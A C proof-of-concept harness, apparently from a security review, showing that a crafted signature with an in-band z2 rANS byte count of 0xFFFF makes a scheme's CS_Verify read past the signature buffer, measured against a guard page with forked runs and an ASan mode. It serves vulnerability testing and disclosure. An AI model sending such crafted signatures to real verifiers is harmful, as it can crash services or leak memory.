/* sign-07-11: a full-length CS signature whose in-band z2 rANS byte count is 0xFFFF makes
 * CS_Verify read past the signature. The signature is placed so that it ends
 * `slack` bytes before a PROT_NONE page; the slack is zero-filled. */
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <unistd.h>
#include "params.h"
#include "cs.h"
#include "drng.h"
DRNG_ctx drng_algorithm;
static uint8_t pk[PUBLICKEYBYTES], sk[SECRETKEYBYTES], sig[SIGNATUREBYTES];
static const uint8_t msg[28] = "CS full-length cnt witness";
static size_t z2off(void)
{
    return POLYC_PACKEDBYTES + POLYZ0L_PACKEDBYTES + POLYZ0H_PACKEDBYTES + l * POLYZ1L_PACKEDBYTES + POLYZ1H_PACKEDBYTES;
}
/* verify a copy of s placed `slack` bytes before an inaccessible page; returns
 * 0/1 for accept/reject, 128+signal on a fault */
static int guarded(const uint8_t *s, size_t slack)
{
    size_t pg = (size_t)sysconf(_SC_PAGESIZE), len = SIGNATUREBYTES + slack;
    size_t np = (len + pg - 1) / pg;
    uint8_t *m = mmap(NULL, (np + 1) * pg, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (m == MAP_FAILED || mprotect(m + np * pg, pg, PROT_NONE)) return -1;
    uint8_t *p = m + np * pg - len;
    memcpy(p, s, SIGNATUREBYTES);
    memset(p + SIGNATUREBYTES, 0, slack);
    fflush(stdout);
    pid_t c = fork();
    if (c == 0) _exit(CS_Verify(pk, msg, sizeof msg, p) ? 0 : 1);
    int st;
    waitpid(c, &st, 0);
    munmap(m, (np + 1) * pg);
    return WIFSIGNALED(st) ? 128 + WTERMSIG(st) : WEXITSTATUS(st);
}
int main(int argc, char **argv)
{
    uint8_t seed[48];
    memset(seed, 0x42, sizeof seed);
    init_random_number(&drng_algorithm, seed, sizeof seed);
    CS_KeyGen(pk, sk);
    if (CS_Sign(sig, sk, msg, sizeof msg) != 0) { puts("sign failed"); return 2; }
    size_t o = z2off();
    unsigned cnt = sig[o] | sig[o + 1] << 8;
    int c0 = guarded(sig, 0);
    printf("lambda=%d SIGNATUREBYTES=%d z2 count field at %zu: %u of %d; honest signature ending at a guard page: %s\n",
           lambda, SIGNATUREBYTES, o, cnt, POLYZ2_PACKEDBYTES - 2, c0 == 0 ? "accepted" : c0 == 1 ? "rejected" : "FAULT");
    uint8_t bad[SIGNATUREBYTES];
    memcpy(bad, sig, sizeof bad);
    bad[o] = 0xff; bad[o + 1] = 0xff;            /* in-band count 65535 */
    memset(bad + o + 2, 0, POLYZ2_PACKEDBYTES - 2);
    bad[o + 2 + 2] = 0x80;                       /* initial rANS state 2^23 */
    if (argc > 1 && strcmp(argv[1], "asan") == 0) {
        uint8_t *h = malloc(SIGNATUREBYTES);
        memcpy(h, bad, SIGNATUREBYTES);
        printf("asan run: verify=%d\n", CS_Verify(pk, msg, sizeof msg, h));
        return 0;
    }
    int r0 = guarded(bad, 0);
    size_t lo = 0, hi = 70000;                   /* smallest slack with no fault */
    if (guarded(bad, hi) >= 128) { puts("still faults at 70000"); return 1; }
    while (lo + 1 < hi) { size_t mid = (lo + hi) / 2; if (guarded(bad, mid) >= 128) lo = mid; else hi = mid; }
    printf("crafted full-length signature at a guard page: %s; it reads %zu bytes past the signature (fault with %zu bytes of zero slack, %s with %zu)\n",
           r0 >= 128 ? "FAULT" : "no fault", hi, lo, guarded(bad, hi) == 1 ? "rejected" : "accepted", hi);
    return 0;
}
